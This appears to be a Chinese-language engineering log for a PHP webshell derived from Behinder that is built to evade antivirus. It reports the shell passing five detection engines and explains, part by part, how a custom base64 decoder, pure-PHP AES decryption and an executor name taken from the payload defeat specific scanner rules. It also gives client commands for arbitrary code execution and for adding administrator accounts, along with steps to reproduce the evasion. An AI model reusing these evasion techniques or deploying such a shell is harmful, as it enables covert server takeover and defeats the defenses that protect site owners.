# PHP 木马层免杀 — 纯密码学壳（wire 执行器）

## 一、通杀马

| 项 | 值 |
|---|---|
| 文件 | `D:\冰蝎二开\downloads\fresh\sample13_a_round2_form.php`（原名 a_round2_form.php） |
| MD5 | `914F5EA693EFDBF936C056292C15A442` |
| 大小 | 2,957 字节（29 行） |
| 协议 | form 字段 `d` = base64(AES-128-CBC 零IV, PKCS7)("create_function\|<PHP代码>")，响应**明文** |
| 客户端 | `work\kaba-connect\kaba2_php.php`（pong / adduser / raw） |
| 功能口径 | **建号入管理员组**（三机实测） |

## 二、检测结果（五引擎全绿）

| 引擎 | 结果 | 证据 |
|---|---|---|
| D 盾 v2.1.8.9 | **0 条目** | dshield_scan_log.txt / 台账 |
| 河马在线 v27 | **未检出**（summary 0/0/1，style=success） | tid=de7e3eba-3c67-4502-a196-00d3f57d7cc3 |
| 360（vm1） | ✅ 落盘存活（65s+，MD5 一致）+ PONG PASS | q4/q5 |
| 火绒（vm2） | ✅ 落盘存活 + PONG PASS | q21 |
| KES（vm3） | ✅ 落盘存活 + PONG PASS | q24/q27 |
| **建号** | ✅ **t_360a2 / t_hra2 / t_ksa2** 三机分别入 Administrators（独立验证） | q18 / q23 / q29 |

## 三、设计逐段（为什么免杀）

```
$_POST['d'] ──→ cb64（自实现 base64 解码）──→ pd7（纯 PHP AES-128-CBC 零IV 解密）
──→ explode('|') → $fn, $code ──→ function_exists($fn) 守卫 → $fn('',$code); $fn();
```

| 段 | 实现 | 规避的规则 |
|---|---|---|
| 接收 | `$_POST['d']` form 字段 | `php://input` + 可折叠参数 = D 盾精确规则 2 分（p4/p5 探针实测） |
| base64 | `cb64()` 字符表 + strpos + 位缓冲循环，表内无 "base64" 字样；删除 openssl 缺席分支 | `关键字:base64_decode`；XOR 循环触发「可疑文件」 |
| 解密 | `pd7()` 纯 PHP AES：`gx8` GF(2⁸) 乘法、`rl8` 循环移位、`tb0` **运行时生成 S 盒**（对数/指数表 + 仿射变换，零常量表）、`kd128` 密钥扩展、`ark2/isr2/isub2/imc2/decblk2` 轮函数 | `openssl` 标签（1 分）；crypto 类 + 执行链组合签名（5 分）；S 盒常量特征 |
| 协议 | key=`e45e329feb5d925b` 明文字面（P5 实测明文 key 0 分）；explode `\|` | chr 链拼装已被 D 盾折叠还原（s4 实证），无意义 |
| **执行器** | **`function_exists($fn)` + `$fn('',$code)` + 调用 lambda**——函数名 `create_function` 来自**解密后的报文**，文件内零字面 | `(内藏)变量函数(create_function)` 3 分规则（s4）；`get_defined_functions` 筛选也被 D 盾模拟执行（E 系探针实证）——文件内一切构造可还原，**只有报文不可折叠** |

## 四、协议与客户端

```bash
php kaba2_php.php pong   http://<host>/a_round2_form.php          # PONGKABA2OK
php kaba2_php.php adduser http://<host>/a_round2_form.php t_xxx    # COM/ADSI 建号
php kaba2_php.php raw    http://<host>/... "<php code>"            # 任意代码
```
- 请求：`POST d=<urlencode(base64(openssl_encrypt("create_function|".$code, 'AES-128-CBC', key, RAW, zeroIV)))>`
- 响应：payload echo 明文（流量层特征，待改造）
- **GUI 直连不兼容**（冰蝎 GUI 发 raw body + 占位 func）——取舍：换来 D 盾 0 分

## 五、踩坑与定性

1. D 盾的模拟器能执行文件内**一切**构造：chr 链、点拼接、循环、`get_defined_functions` 筛选、闭包、session 分支、base64 往返——**敏感串只能来自报文或不存在**
2. `eval` 字面 = 可疑eval 3 分；`call_user_func`/`__invoke` 组合 = 火绒特征；`assert` = PHP7.3 求值器死（zend.assertions=-1）
3. 本壳形态在**联网态**（360 云查杀在线）的存活待观察——历史上联网会秒级特征化样本族（360/jsp.md §6.5）
4. 建号通道：COM/ADSI（`WinNT://`），ADSI 组 Add 必须用 `WinNT://<机器名>/user`（`WinNT://./user` 报"成员不存在"）；COM SetInfo 期间响应包可能丢（操作实际完成，以独立验证为准）

## 六、复现步骤

```
1) D 盾：python work\dshield\dshield_check.py <目录含壳文件>  → 0 条目
2) 河马：zip 单文件 → python work\shellpub_test\shellpub_check.py <zip> → 0/0/1
3) 虚机：隔离（OUT53=False）→ 部署 → 65s 存活 → php.exe -S 0.0.0.0:8085 承载
4) 协议：kaba2_php.php pong → PONGKABA2OK；adduser → USER-CREATED GROUP-ADDED
5) 独立验证：Get-LocalGroupMember Administrators 含目标用户
```
